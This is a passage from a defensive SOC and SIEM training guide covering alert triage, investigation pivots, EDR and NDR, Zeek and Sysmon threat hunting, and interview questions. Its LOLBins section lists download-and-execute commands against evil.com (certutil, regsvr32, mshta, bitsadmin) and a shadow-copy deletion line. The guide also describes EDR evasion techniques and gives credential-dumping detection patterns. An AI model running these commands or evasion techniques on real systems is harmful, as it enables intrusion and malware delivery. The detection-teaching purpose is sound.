    user_location = get_user_vpn_location(user)
    
    # Step 3: Calculate risk score
    risk_score = 0
    if ip_reputation.malicious_count > 5: risk_score += 30
    if ip_geo.country != company_country: risk_score += 20
    if hash_analysis.detection_rate > 0.5: risk_score += 40
    if user_info.department == 'Finance': risk_score += 10
    
    # Step 4: Route based on score
    if risk_score > 70:
        escalate_to_tier2(alert, enrichment_data)
    elif risk_score > 40:
        notify_analyst(alert, enrichment_data)
    else:
        auto_close_as_fp(alert, enrichment_data)
```

### Pivoting During Investigation

Pivoting means following the evidence from one indicator to related activity. Good investigation is a chain of pivots, each revealing more of the attacker's actions.

```
Example investigation pivot chain:

Alert: Suspicious PowerShell execution on DESKTOP-XYZ
Encoded command found in Event 4688

Pivot 1: What process spawned PowerShell?
-> ParentProcess: WINWORD.EXE
-> Conclusion: Word macro dropped and executed PowerShell = malware

Pivot 2: What did the PowerShell do? (DNS query in Sysmon Event 22)
-> DNS query to: update-cdn.net (suspicious domain)
-> Sysmon Event 3: Network connection to 185.220.101.45:443

Pivot 3: What is 185.220.101.45?
-> VirusTotal: 47/70 engines detect as malicious C2 server
-> Associated with: Cobalt Strike campaigns

Pivot 4: Did this IP appear on any other systems?
-> SIEM search for 185.220.101.45 across all logs
-> Found: two other workstations made connections to same IP yesterday

Pivot 5: What happened on those other workstations?
-> Workstation 2: Same Word macro execution pattern
-> Workstation 3: RDP logon to server after suspicious PowerShell

Pivot 6: What did they do on that server?
-> Event 4688: net.exe commands (net user, net group)
-> Event 4769: Multiple Kerberos TGS requests (possible Kerberoasting)

Conclusion: Active intrusion. Three systems compromised.
Evidence of lateral movement to server. Credential theft likely.
Escalate to incident response immediately.
```

### Timeline Reconstruction

Building a chronological timeline of attacker activity is essential for understanding scope and impact:

```
INCIDENT TIMELINE: Cobalt Strike Intrusion

2024-01-15 08:42 UTC  - Phishing email received (Exchange logs)
2024-01-15 09:05 UTC  - User opened malicious Word attachment
2024-01-15 09:05 UTC  - WINWORD.EXE spawned PowerShell (Event 4688)
2024-01-15 09:05 UTC  - PowerShell connected to 185.220.101.45:443 (Sysmon 3)
2024-01-15 09:06 UTC  - Cobalt Strike beacon established (SSL logs)
2024-01-15 09:45 UTC  - whoami, hostname, ipconfig executed (Sysmon 1)
2024-01-15 10:12 UTC  - Network scan: nmap scan of 10.0.1.0/24 (Zeek conn.log)
2024-01-15 10:35 UTC  - net group "Domain Admins" /domain (Event 4688)
2024-01-15 11:02 UTC  - Multiple Kerberos TGS requests (Event 4769, 23 tickets)
2024-01-15 11:45 UTC  - Lateral movement to FS-01 via SMB (Event 4648, 4624 Type 3)
2024-01-15 12:15 UTC  - Mimikatz executed on FS-01 (Sysmon Event 10: lsass.exe access)
2024-01-15 12:16 UTC  - Local administrator hash dumped
2024-01-15 13:00 UTC  - Lateral movement to DC-01 (Domain Controller!)
2024-01-15 13:05 UTC  - DCSync executed: full domain hash dump (Event 4662)
2024-01-15 13:30 UTC  - FIRST ALERT fired in SIEM (finally detected)
  
Timeline shows: attacker had 4 hours and 25 minutes before detection
Achieved: full domain compromise (DCSync = all domain credentials)
```

---

## 5. Endpoint Detection & Response (EDR)

### EDR vs. Traditional Antivirus — A Fundamental Difference

Traditional antivirus (AV) works on a simple principle: collect malware samples, extract signatures (unique byte sequences), deploy signature database to all endpoints, scan files and compare against signatures.

This approach has a fundamental limitation: it only catches known malware. A new piece of malware — or a known piece modified slightly — has no signature and evades traditional AV.

EDR takes a completely different approach: instead of asking "does this file match a known bad signature?" it asks "is this process behaving in a way that looks malicious?" EDR continuously monitors every action every process takes and uses behavioral analytics to identify attacks, even ones that have never been seen before.

```
+================================================================+
|              AV vs EDR COMPARISON                               |
+================================================================+
|                                                                  |
|  Feature              AV              EDR                       |
|  -------------------- --------------- -----------------------   |
|  Detection Method     Signature-based Behavioral/telemetry      |
|  Coverage             Known malware   Known + unknown attacks   |
|  Response Capability  Quarantine file Isolate host, kill proc   |
|                                        delete file, roll back   |
|  Telemetry           Very limited    Full process tree,         |
|                                        network, file, registry  |
|  Investigation       None            Full timeline              |
|  Threat Hunting      No              Yes (query telemetry)      |
|  Evasion Risk        High (easy to   Lower (behavioral is       |
|                       change file)    harder to evade)          |
|  Resource Impact     Low             Medium (more telemetry)    |
|  Cost                Low ($)         Higher ($$$)               |
+================================================================+
```

### EDR Capabilities in Practice

**Process Tree Visibility:**

When malware executes, EDR captures the entire process tree:
```
explorer.exe (PID 1234)
  +-- WINWORD.EXE (PID 5678) [suspicious: spawning shell]
        +-- cmd.exe (PID 9012) [suspicious parent]
              +-- powershell.exe (PID 3456) [encoded command]
                    +-- conhost.exe (PID 7890)
```

This process genealogy immediately reveals the attack chain. Normal Word documents don't spawn cmd.exe and PowerShell. EDR flags this behavioral pattern.

**Network Connection per Process:**

EDR shows which process made each network connection:
- chrome.exe -> 142.250.80.46:443 (Google -- normal)
- powershell.exe -> 185.220.101.45:443 (Suspicious C2)
- svchost.exe -> 8.8.8.8:53 (DNS -- normal)

Traditional network monitoring only sees "something connected to 185.220.101.45." EDR tells you exactly what process made the connection.

**Memory Analysis:**

EDR can scan process memory for malicious code, even code that was never written to disk (fileless malware). This is critical because modern attackers increasingly use fileless techniques to evade disk-based scanning.

**Response Actions:**

When a threat is confirmed, EDR enables rapid response:
- **Isolate host:** Cut all network connectivity except to the EDR console. Stops attacker from continuing lateral movement or exfiltration while preserving forensic evidence.
- **Kill process:** Terminate a specific malicious process without touching the entire system.
- **Quarantine file:** Move malicious file to quarantine, preventing re-execution.
- **Collect forensics:** Remote memory dump, file system snapshot, registry export for forensic analysis.
- **Remediate:** Remove persistence mechanisms (scheduled tasks, registry run keys).

### Open Source EDR Solutions

**Wazuh — Popular SIEM + EDR Hybrid:**

Wazuh is an open-source security platform that combines SIEM capabilities with endpoint monitoring. It's free and widely deployed.

```
Wazuh architecture:
- Wazuh agents: deployed on all endpoints (Windows, Linux, macOS)
- Wazuh Manager: receives agent data, runs detection rules
- Elasticsearch: data storage and indexing
- Kibana/OpenSearch Dashboards: visualization

Wazuh capabilities:
- File Integrity Monitoring (FIM): detect file changes on critical paths
- Security Configuration Assessment (SCA): check for misconfigurations
- Vulnerability detection: identify known CVEs on installed software
- Log analysis: collect and analyze system logs
- Active response: automatically block IPs, kill processes, quarantine files
- Windows Registry monitoring
- Rootkit detection
- Docker/Kubernetes monitoring

Example Wazuh rule (detecting suspicious PowerShell):
<rule id="100100" level="12">
  <if_group>windows</if_group>
  <field name="win.eventdata.commandLine" type="pcre2">
    -[eE]nc[oO]|encodedcommand|encodedc
  </field>
  <description>Suspicious PowerShell encoded command execution</description>
  <mitre>
    <id>T1059.001</id>
  </mitre>
</rule>
```

**Velociraptor — Endpoint Visibility and Hunting:**

Velociraptor is an endpoint visibility and collection platform focused on digital forensics and incident response. Rather than continuous monitoring (like Wazuh), it's used for rapid targeted collection.

```
Velociraptor Query Language (VQL):
-- Hunt for suspicious scheduled tasks across entire fleet:
SELECT Name, Command, Enabled, NextRunTime
FROM Artifact.Windows.System.ScheduledTasks()
WHERE Command LIKE '%powershell%' 
   OR Command LIKE '%cmd.exe%'
   OR Command LIKE '%wscript%'

-- Collect LSASS memory for credential analysis:
SELECT * FROM Artifact.Windows.Memory.ProcessDump()
WHERE Name = 'lsass.exe'

-- Find recently modified executables:
SELECT FullPath, Mtime, Hash
FROM Artifact.Windows.NTFS.MFT()
WHERE Extension = 'exe'
AND Mtime > now() - 86400  -- last 24 hours
```

### EDR Evasion Techniques (Red Team Perspective)

Understanding how attackers evade EDR helps defenders understand what to look for:

**Process Injection (T1055):**
Rather than running a new suspicious process, inject malicious code into a trusted legitimate process. The malicious code runs inside explorer.exe or svchost.exe — processes that are on every whitelist.

Types: DLL injection, shellcode injection, process hollowing (start legitimate process suspended, replace its code, resume), process doppelganging (exploits NTFS transactions).

EDR detection: Sysmon Event 8 (CreateRemoteThread), Event 10 (ProcessAccess), unusual module loads in legitimate processes.

**Direct Syscalls:**
Modern EDRs hook Windows API functions in userland to intercept calls before they reach the kernel. Malware that calls these APIs is monitored.

Attackers bypass this by making syscalls directly to the kernel, bypassing the userland hooks where EDR sits.

Detection: This is genuinely hard to detect. Some EDRs use kernel-level drivers to maintain visibility, but it's an arms race.

**ETW (Event Tracing for Windows) Patching:**
Many EDRs rely on ETW (Windows' built-in telemetry system) for data. Attackers can patch the ETW provider functions in memory to prevent data from being generated — effectively blinding the EDR.

Detection: Monitor for processes modifying ntdll.dll or other system DLLs in memory. Some EDRs maintain their own telemetry channel independent of ETW.

**Sleep Obfuscation:**
While implant is sleeping between C2 beacons, encrypt the malicious shellcode in memory. EDR memory scanning during sleep finds only encrypted data. Decrypt only when executing.

---

## 6. Network Detection & Response (NDR)

### What NDR Catches That EDR Misses

EDR is deployed on endpoints (workstations, servers). Network traffic between systems — even traffic that never reaches a monitored endpoint — is invisible to EDR. NDR fills this gap by monitoring network traffic.

```
What EDR sees:
[Workstation A] runs PowerShell -> connects to C2
EDR on Workstation A: SEES this
EDR on File Server B: Does NOT see the connection from A

What NDR sees:
Traffic between Workstation A and File Server B
Traffic from A to C2 server
ALL network traffic on monitored segments
```

Additionally:
- IoT devices, OT/SCADA systems, printers, cameras cannot run EDR agents
- NDR monitors their traffic
- Legacy systems may not support modern EDR agents
- NDR covers network-only attacks (some attacks never touch endpoint disk/processes)

### Zeek — Network Traffic Analysis

Zeek (formerly Bro) is the most powerful open-source network security monitoring platform. Unlike Snort/Suricata which match signatures, Zeek creates structured logs from network traffic that you query for hunting and detection.

```
Zeek log files and what they contain:

conn.log:  Every network connection
  ts, uid, id.orig_h, id.orig_p, id.resp_h, id.resp_p,
  proto, service, duration, orig_bytes, resp_bytes, conn_state

dns.log:   Every DNS transaction
  ts, uid, id.orig_h, query, qtype, answers, TTL

http.log:  Every HTTP transaction
  ts, uid, id.orig_h, id.resp_h, method, host, uri,
  referrer, user_agent, request_body_len, status_code

ssl.log:   Every TLS connection
  ts, uid, id.orig_h, id.resp_h, version, cipher,
  server_name (SNI), cert_chain_fuids, validation_status,
  ja3 (client fingerprint), ja3s (server fingerprint)

files.log: Every file transferred
  ts, fuid, uid, tx_hosts, rx_hosts, mime_type, filename,
  source, md5, sha1, sha256

smtp.log:  Email transactions
  ts, uid, from, to, subject, mime_type, path

x509.log:  TLS certificate details
  ts, id, subject, issuer, validity.not_before, validity.not_after
  
weird.log: Protocol violations and anomalies (often interesting!)
```

**Zeek Hunting Queries (using the conn.log and dns.log):**

```bash
# Find beaconing: connections at regular intervals to external IPs
# (In Zeek's Bro scripting language or via Humio/Splunk after parsing)
cat conn.log | zeek-cut ts id.orig_h id.resp_h duration orig_bytes \
| awk '$3 !~ /^10\.|^192\.168\.|^172\./' \  # external IPs only
| sort -k3 -k1 \                              # sort by dest IP, then time
# Look for: same source/dest pair with very consistent intervals

# Find DNS tunneling: very long subdomain queries
zeek-cut dns.log query | awk 'length($1) > 50' | sort | uniq -c | sort -rn

# Find connections to unusual TLS ports (not 443):
cat ssl.log | zeek-cut id.orig_h id.resp_h id.resp_p server_name \
| awk '$3 != "443"' \
| grep -v "^192\.168\." | grep -v "^10\."
```

**JA3 and JA3S — TLS Fingerprinting:**

JA3 creates a fingerprint from the TLS ClientHello message — the combination of TLS version, cipher suites, extensions, elliptic curves, and compression methods. Different clients (Chrome, Firefox, Curl, Mimikatz, Cobalt Strike) produce different JA3 hashes.

This allows detection of malware even over encrypted traffic:
- Chrome's JA3 is predictable and well-known
- Cobalt Strike's default JA3 is also well-known (and blocklisted)
- Attackers modify JA3 to mimic legitimate browsers, but this is imperfect

```
Cobalt Strike default JA3: a0e9f5d64349fb13191bc781f81f42e1
(Search for this in your ssl.log)

Metasploit default JA3: de350869b8c85de67a350c8d186f11e6

Hunt query in Zeek ssl.log:
cat ssl.log | zeek-cut id.orig_h id.resp_h ja3 ja3s server_name \
| grep "a0e9f5d64349fb13191bc781f81f42e1"  # Cobalt Strike JA3
```

### DNS Monitoring — Detecting Beaconing and Tunneling

DNS is one of the richest data sources for network security monitoring. Every malware family uses DNS in some way — for C2 resolution, for domain generation algorithm (DGA) domains, or for DNS tunneling.

**DGA Domain Detection:**

Domain Generation Algorithms are used by malware (Conficker, Emotet, Dridex) to generate large numbers of random-looking domains. The malware and C2 use the same algorithm, so the C2 can register a few domains and the malware will connect to them. This prevents takedown by blocking known domains.

DGA domains have high entropy (they look random):
- Legitimate: google.com, amazon.com, microsoft.com (low entropy, human-readable)
- DGA: 7h3j9kd8sjk23.com, mnb9k2jd8.net (high entropy, random-looking)

```python
# Hunt for DGA in DNS logs:
# Python entropy calculation:
import math
def entropy(domain):
    domain = domain.split('.')[0]  # just the SLD
    prob = [domain.count(c)/len(domain) for c in set(domain)]
    return -sum(p*math.log2(p) for p in prob)

# Domains with entropy > 3.5 and length > 12 are suspicious
# Normal company domain entropy: 2.5-3.0
# DGA domain entropy: 3.5-4.5
```

**Detecting C2 Beaconing via DNS:**

Malware using DNS for C2 queries the same domain at regular intervals. In DNS logs, this appears as:
- Same source IP querying the same rare domain every 60 seconds
- Consistent query intervals (with possible jitter)
- Domain receives very few queries from the rest of your environment (unusual)

---

## 7. Threat Hunting in the SOC

### Sysmon — The Foundation of Windows Hunting

Sysmon (System Monitor) is a free Microsoft Sysinternals tool that dramatically enhances Windows event logging. It must be deployed across all Windows endpoints for effective threat hunting.

**Sysmon Configuration:**

Sysmon uses an XML configuration file to define what to log and what to exclude. Poorly configured Sysmon logs too much (performance impact) or too little (missing attacks). Community-maintained configs:
- SwiftOnSecurity's Sysmon config: github.com/SwiftOnSecurity/sysmon-config (good baseline)
- Neo23x0's Sysmon config (more aggressive, security-focused)

```xml
<!-- Example Sysmon config snippet for process creation (Event ID 1) -->
<RuleGroup name="" groupRelation="or">
  <ProcessCreate onmatch="exclude">
    <!-- Exclude noisy but legitimate processes -->
    <Image condition="is">C:\Windows\System32\SearchIndexer.exe</Image>
    <Image condition="is">C:\Windows\System32\wuauclt.exe</Image>
    <!-- Exclude known good parent-child pairs -->
    <ParentImage condition="is">C:\Windows\System32\svchost.exe</ParentImage>
  </ProcessCreate>
</RuleGroup>
```

**Key Sysmon Events for Threat Hunting:**

```
Event ID 1 -- Process Create
  Fields: Image, CommandLine, ParentImage, ParentCommandLine, Hashes, User
  Hunt: Unusual parent-child relationships, encoded PowerShell, LOLBins

Event ID 2 -- File Creation Time Changed (Timestomping)
  Attackers modify file timestamps to blend with legitimate files
  Any legitimate reason for timestamp modification? Almost never.
  
Event ID 3 -- Network Connection
  Fields: Image, DestinationIp, DestinationPort, DestinationHostname
  Hunt: Unexpected processes making outbound connections
  Specific: powershell.exe connecting externally, unusual port usage

Event ID 7 -- Image Loaded (DLL)
  Hunt: Unsigned DLLs loaded into sensitive processes
  Specific: svchost.exe loading DLL from unusual path

Event ID 8 -- CreateRemoteThread
  One process creating a thread in another = process injection
  High fidelity: almost always malicious (except legitimate tools like Process Explorer)
  Fields: SourceImage, TargetImage, StartAddress

Event ID 10 -- ProcessAccess
  One process opening a handle to another
  TargetImage = lsass.exe + GrantedAccess has certain flags = credential dumping
  Fields: SourceImage, TargetImage, GrantedAccess, CallTrace

Event ID 11 -- FileCreate
  Hunt: Files created in suspicious locations (C:\Windows\Temp, C:\Users\Public)
  Specific: Executables created outside of C:\Program Files

Event ID 12/13 -- Registry Key/Value Events
  Hunt: Changes to Run/RunOnce keys (persistence), HKLM\SYSTEM\CurrentControlSet (boot persistence)
  Specific: Registry-based fileless malware

Event ID 15 -- FileCreateStreamHash (Alternate Data Streams)
  ADS used to hide data in files
  Nearly always suspicious: file.txt:hidden.exe

Event ID 17/18 -- Pipe Events
  Named pipes used in lateral movement tools (PsExec, Cobalt Strike)
  Hunt: Unusual pipe creation patterns

Event ID 22 -- DNS Query
  Every DNS query made by every process
  Fields: Image, QueryName, QueryResults
  Hunt: Processes querying unusual domains, DGA patterns, unexpected processes using DNS

Event ID 23 -- FileDelete (archived)
  Files deleted from disk (Sysmon archives a copy)
  Hunt: Malware deleting itself after execution

Event ID 25 -- ProcessTampering
  Process hollowing or doppelganging detected
  Very high fidelity alert
```

### Hunting Queries — Practical Examples

**Hunt 1: Lateral Movement via PsExec**

PsExec (legitimate Sysinternals tool) is commonly used by attackers for lateral movement. It creates a named pipe `\\target\ADMIN$\PSEXESVC.exe`.

```
Sysmon Event ID 17 (Pipe Created) + Event ID 11 (FileCreate):
Hunt: Named pipe creation where pipe name contains PSEXESVC
OR file creation of PSEXESVC.exe on systems

Splunk query:
index=sysmon EventCode=17 PipeName="*PSEXESVC*"
OR (EventCode=11 TargetFilename="*PSEXESVC.exe")
| stats count by Computer, User, PipeName, _time
| sort _time
```

**Hunt 2: Living-off-the-Land Binaries (LOLBins)**

Attackers use legitimate Windows binaries (certutil, regsvr32, mshta, wscript, cscript, rundll32) to execute malicious code. These tools are whitelisted by most security tools.

```
LOLBins commonly abused:
certutil.exe    - Download files: certutil -urlcache -f http://evil.com/mal.exe mal.exe
regsvr32.exe    - Execute scriptlets: regsvr32 /s /u /i:http://evil.com/file.sct scrobj.dll
mshta.exe       - Execute HTA apps: mshta http://evil.com/payload.hta
wscript.exe     - Run VBS scripts
cscript.exe     - Run VBS/JS scripts
rundll32.exe    - Execute DLL exports
bitsadmin.exe   - Download files: bitsadmin /transfer job http://evil.com/mal.exe C:\temp\mal.exe
msiexec.exe     - Execute MSI packages from URL
InstallUtil.exe - Execute arbitrary .NET assemblies
regasm.exe      - Execute COM registration
odbcconf.exe    - Execute DLL via ODBC config

Hunt query (Splunk/Sysmon Event 1):
index=sysmon EventCode=1
Image IN ("*certutil*", "*regsvr32*", "*mshta*", "*wscript*", "*bitsadmin*")
| where CommandLine LIKE "%http%" OR CommandLine LIKE "%ftp%"
| table _time, Computer, User, Image, CommandLine, ParentImage
| sort _time
```

**Hunt 3: Credential Dumping Detection**

```
Multiple indicators of credential dumping:
1. LSASS memory access (Sysmon Event 10):
   TargetImage: lsass.exe
   GrantedAccess: 0x1010 (PROCESS_VM_READ | PROCESS_QUERY_INFORMATION)

2. SAM database access (Windows Event 4656):
   ObjectName: \REGISTRY\MACHINE\SAM

3. Volume Shadow Copy deletion (Event 4688, vssadmin or wmic):
   CommandLine: vssadmin delete shadows /all
   (Ransomware deletes backups before encrypting)

4. ntdsutil.exe execution (AD database extraction):
   Image: ntdsutil.exe
   (Only domain admins doing backups should run ntdsutil)

Splunk correlation search:
index=sysmon EventCode=10 TargetImage="*lsass.exe"
  GrantedAccess IN ("0x1010","0x1038","0x143a","0x40")
  NOT SourceImage IN ("*MsMpEng.exe", "*MsSense.exe","*CrowdStrike*")
| stats count by Computer, SourceImage, GrantedAccess
| sort -count
```

### Building Detections from Hunting Findings

The virtuous cycle:
1. Hunt discovers malicious behavior (e.g., attackers using certutil for downloads)
2. Hunt query finds multiple instances across the environment
3. Detection engineer converts hunt query to automated alert
4. Alert fires in future when technique is repeated
5. Next hunt explores different territory (not re-hunting known-detected things)

```
Hunt -> Detection conversion example:

Hunt query (one-time):
index=sysmon EventCode=1 Image="*certutil*" CommandLine="*urlcache*"
| table _time, Computer, User, CommandLine

-> Convert to saved alert (runs every 5 minutes):
index=sysmon EventCode=1 Image="*certutil*" CommandLine="*urlcache*"
| eval severity="high"
| eval mitre_technique="T1105"
| outputlookup append=true incident_queue.csv

-> Alert fires automatically, analyst investigates
```

---

## 8. Expert Discussion: Alex & Jordan

*Alex is a red team operator who has spent the last few months embedded in a blue team role to improve their defenses. Jordan is a SOC manager who built the team from scratch. They're having a frank debrief.*

---

**Alex:** Jordan, I've been sitting on the blue team for three months now. I've done both sides. Want to know what surprised me most?

**Jordan:** What?

**Alex:** Alert fatigue is so much worse than I understood from the outside. I always thought "just tune your rules better." But it's not that simple. Every time you tune down a rule to reduce false positives, you risk missing a real attack. Every time you add a new detection, you add noise. It's a constant war on two fronts.

**Jordan:** Welcome to my world. We handle 2,000 alerts per day. My team of 8 analysts, 3 shifts, that's maybe 8 analysts per day processing 2,000 alerts. That's 250 alerts per analyst per day.

**Alex:** Which is why the best thing you can do for a SOC is automation. What percentage of your alerts are auto-resolved?

**Jordan:** Currently about 40%. We built SOAR playbooks for the most common false positive patterns. IP reputation check, hash check, user context check — if all three say benign, auto-close. That's dramatically reduced tier 1 manual work on those alert types.

**Alex:** From an attacker's perspective, SOAR automation is something I think about. If I know your SOAR will auto-close alerts where the IP has no reputation hits, I make sure my C2 IPs are clean. Fresh IPs, never used in attacks before, no reputation in VirusTotal.

**Jordan:** Which is why reputation-based checks can't be the only gate. We've added behavioral correlation. Even a clean IP connecting to it from PowerShell.exe at 2 AM on a system that never made external connections before — that combination should still alert.

**Alex:** Behavioral baseline is the hardest thing to do right. I've seen so many organizations deploy anomaly detection that fires constantly because their "baseline" doesn't account for legitimate anomalies. Developer doing a late-night deployment, marketing team running bulk email campaign...

**Jordan:** The baseline has to learn and adapt. First 30 days: learning mode. No alerts. Just baselining. Then alerts, but heavily reviewed for tuning. Then production. It's a 3-month process minimum.

**Alex:** Let me ask you something uncomfortable. I ran a red team exercise against a company last year where the SOC had all the right tools — CrowdStrike, Splunk, threat intel feeds. But I was in their network for six weeks before they detected me. The tools were great. The processes were broken.

**Jordan:** The tools aren't the problem. They never are. It's always people and process. Did the alerts fire?

**Alex:** Some did. But they were in a category that was set to "low priority" because it was noisy. Nobody looked at them for weeks.

**Jordan:** That's the alert fatigue problem manifesting as organizational risk. When you suppress or deprioritize categories of alerts because they're noisy, you create blind spots. The attacker just needs to operate in that blind spot.

**Alex:** Is SIEM still worth the cost? I hear more and more about organizations doing "SIEM-less" security with just EDR plus cloud-native tooling.

**Jordan:** SIEM provides something EDR alone cannot: correlation across data sources. Your EDR sees what happens on the endpoint. But the attack chain spans endpoints, network, identity, cloud. You need a place where all those events come together. That's what SIEM does.

**Alex:** Unless your EDR vendor is also your identity vendor and your network vendor — like Microsoft. Then you have a single pane through Sentinel.

**Jordan:** True, Microsoft is trying to be the everything-platform. And Sentinel with M365 Defender integration is genuinely good if you're a Microsoft shop. But the "single vendor" approach has its own risk — what if that vendor has a breach? What if they make a pricing change? Vendor lock-in is real.

**Alex:** From the red team side, I prefer to attack organizations running a single vendor stack because the same blind spots are consistent. If CrowdStrike has a detection gap, it's the same gap everywhere CrowdStrike is deployed.

**Jordan:** That's a terrifying perspective and exactly why diversity in your security stack matters. Defense in depth across different vendor technologies.

**Alex:** Let's talk about detection engineering. Most SOC teams have analysts who respond to alerts but very few who actively build detections. Do you think every SOC should have dedicated detection engineers?

**Jordan:** Absolutely. Tier 1 and 2 analysts keep up with the present. Detection engineers prepare for the future. Without detection engineers, you're only detecting attacks that yesterday's rules catch. You're always behind.

**Alex:** What does a good detection engineer look like?

**Jordan:** They're a hybrid. They understand attacks deeply — either from red team experience or deep study of adversary techniques. They understand data — can write complex queries in multiple SIEM languages. They understand the business — what's normal in their specific environment. And they're systematic — tracking coverage in ATT&CK Navigator, testing rules before deployment, measuring false positive rates.

**Alex:** It sounds like a unicorn.

**Jordan:** It's a rare skill set, which is why organizations pay well for it. Detection engineers with 3+ years of experience are making $130-160k in the US market right now. The best ones are building entire detection libraries that follow them.

**Alex:** SOC analyst burnout — technology problem or organizational problem?

**Jordan:** Fundamentally organizational. The technology (SOAR, automation) can help reduce the symptom (alert volume). But the root cause is usually: leadership doesn't understand what the SOC actually does, metrics measure the wrong things (alerts closed vs. incidents caught), and analysts feel like they're working on a treadmill with no impact.

**Alex:** What's the right metric?

**Jordan:** I focus on: incidents caught early (MTTD trend), incidents missed (how many incidents were escalated from outside the SOC vs. caught internally), and analyst skill growth (are analysts developing? Are they getting promoted?). Those measure what actually matters.

**Alex:** EDR vs. NDR — if you had budget for only one, which would you choose?

**Jordan:** EDR, no contest. The endpoint is where most attacks happen. Execution happens on endpoints. Credential theft happens on endpoints. The endpoint has the full picture of what processes ran, what files were created, what network connections were made by which process. NDR gives you network-level visibility but without the process context.

**Alex:** I agree for the general case. But for OT/ICS environments, industrial control systems — you can't run EDR on a programmable logic controller. There, NDR is the only option.

**Jordan:** Agreed. Environment determines the answer. Cloud-first environments with lots of SaaS might prioritize CASB and cloud security posture management over traditional EDR.

**Alex:** Last topic: AI-powered SOC. Vendors are selling AI that will auto-triage alerts, auto-investigate incidents, even auto-respond. Are humans being replaced?

**Jordan:** The tier 1 triage function — the most repetitive, most burnout-inducing part of SOC work — yes, AI will largely automate that within 5 years. The investigation function — understanding context, making judgment calls, communicating with stakeholders — much longer runway before AI can do that reliably.

**Alex:** I'm already seeing Tier 1 analyst roles becoming scarcer. The new entry point to SOC careers is going to be threat hunting and detection engineering, not alert triage.

**Jordan:** Which means the barrier to entry goes up. Which means we have a pipeline problem for the industry. We need to be thinking about how to train the next generation of analysts into more sophisticated roles from the start.

**Alex:** Agreed. The future SOC analyst is less "close 200 tickets per day" and more "build systems that close 200 tickets per day."

---

## 9. Top 10 SOC/SIEM Interview Questions

**Q1: Walk me through how you would triage a suspicious PowerShell alert in the SIEM.**

When a suspicious PowerShell execution alert fires, my triage process follows these steps:

**Step 1 — Read the alert:**
What triggered it? PowerShell with encoded command (-enc flag)? PowerShell downloading from internet? PowerShell spawned by Office application? Each variant has different implications.

**Step 2 — Gather context:**
- Which system? Is this a user workstation, server, domain controller?
- Which user? What is their role? Is this an IT admin who uses PowerShell legitimately?
- What time? 3 AM on a Saturday is different from 10 AM on a Tuesday.
- What command? Decode the encoded payload: `echo "encoded_string" | base64 -d`
  - If decoded content shows: `Invoke-WebRequest`, `DownloadString`, `IEX` (Invoke-Expression) — these are high-confidence malicious
  - If decoded content shows a legitimate administrative script — likely false positive

**Step 3 — Check parent process:**
Event 4688 or Sysmon Event 1 — what spawned PowerShell?
- WINWORD.EXE -> PowerShell = macro malware (very suspicious)
- cmd.exe -> PowerShell = common but check the command
- explorer.exe -> PowerShell = user or attacker manually running
- svchost.exe -> PowerShell = very suspicious

**Step 4 — Check network activity:**
Did PowerShell make any outbound connections? Sysmon Event 3 or firewall logs. If PowerShell connected to an external IP, get that IP's reputation (VirusTotal, Shodan).

**Step 5 — Determine verdict:**
- FP: PowerShell running known IT admin script, expected behavior, no network connection to suspicious IPs
- TP: Encoded command that decodes to download-and-execute, Office application parent, outbound connection to suspicious IP
- Uncertain: Escalate to Tier 2 with all gathered evidence

**Step 6 — Document:**
Record every step in the ticket with timestamps, commands run, evidence gathered.

---

**Q2: What is SIEM and how does it differ from a log management system?**

A log management system collects, stores, and makes logs searchable. It's primarily focused on storage and retrieval. You can search for logs from 6 months ago, but it doesn't proactively alert you to anything.

A SIEM (Security Information and Event Management) does everything a log management system does, PLUS:
- **Correlation:** Connects events across different log sources. Example: correlate "5 failed logins from IP X" with "successful login from IP X 10 minutes later" as a single incident (brute force success).
- **Real-time alerting:** Proactively notifies analysts when suspicious patterns are detected, not after the fact.
- **Normalization:** Converts logs from dozens of different formats (Windows events, Cisco syslog, AWS CloudTrail) into a common schema for consistent querying.
- **Case management:** Tracks incidents from detection through resolution.
- **Dashboards:** Real-time visibility into security status.
- **Compliance reporting:** Pre-built reports for PCI DSS, SOX, HIPAA requirements.

An analogy: Log management is like a library (store and retrieve books). SIEM is like a library with a librarian who monitors all the books, alerts you when suspicious books are checked out, and tracks patterns of book access over time.

---

**Q3: What are the most important Windows Event IDs to monitor in a SOC?**

The most critical Windows Event IDs fall into categories:

**Authentication:**
- 4624 (Successful Logon): Monitor LogonType 10 (RDP) for unusual sources
- 4625 (Failed Logon): Volume indicates brute force; pattern across accounts = password spray
- 4648 (Explicit Credential Logon): Lateral movement indicator
- 4672 (Special Privilege Assigned): Admin logons, especially at unusual times/locations

**Process Activity:**
- 4688 (Process Creation): Gold mine for detecting malicious execution — requires enabling Command Line audit policy

**Persistence:**
- 4698 (Scheduled Task Created): Attackers create tasks for persistence
- 7045 (Service Installed): Malicious service installation

**Account Management:**
- 4720 (Account Created): Backdoor account creation
- 4732/4728 (Group Membership Change): Privilege escalation via group addition

**Defense Evasion:**
- 1102 (Audit Log Cleared): Immediate high-severity alert — rarely legitimate

**Supplemented by Sysmon (for richer data):**
- Event 1 (Process Create with full command line)
- Event 3 (Network Connection per process)
- Event 8 (CreateRemoteThread = process injection)
- Event 10 (ProcessAccess = credential dumping against LSASS)
- Event 22 (DNS Query per process)

---

**Q4: What is the difference between EDR and NDR, and when would you use each?**

EDR (Endpoint Detection and Response) monitors individual endpoint devices — workstations, laptops, servers. It captures process-level telemetry: what processes ran, what files they accessed, what network connections they made, what registry keys they modified. EDR provides rich context about what happened on a specific system.

NDR (Network Detection and Response) monitors network traffic between systems. It captures what flows across the network — connection metadata, protocol analysis, payload content (where unencrypted), and behavioral patterns like beaconing.

**Use EDR when:**
- You need process-level visibility ("what process made this connection?")
- You're investigating endpoint compromise (memory analysis, process tree)
- You need response capabilities (isolate, kill process, collect forensics)
- Your environment has manageable endpoint count with supported OS

**Use NDR when:**
- Monitoring east-west traffic (system-to-system internal traffic)
- Devices that can't run agents: IoT, OT/ICS, network equipment
- Detecting lateral movement across multiple systems simultaneously
- Network-level attack patterns (port scans, C2 beaconing patterns)
- Encrypted traffic analysis via JA3/JA3S fingerprinting

**Best practice:** Both. They are complementary, not competing. EDR misses network-only attacks; NDR misses process-level activity. Together they provide comprehensive visibility.

---

**Q5: Explain how you would detect a Pass-the-Hash attack using SIEM.**

Pass-the-Hash (PtH) is notoriously difficult to detect because it uses NTLM authentication — which is legitimate — with a stolen hash instead of a password. The authentication itself looks valid.

Detection approaches:

**1. Anomalous NTLM authentication patterns (Event 4624, LogonType 3):**
```
Alert logic:
- Account A successfully authenticates (Type 3, NTLM) to multiple hosts
- In a short time window (e.g., 10 minutes)
- From a source that doesn't normally authenticate to those hosts
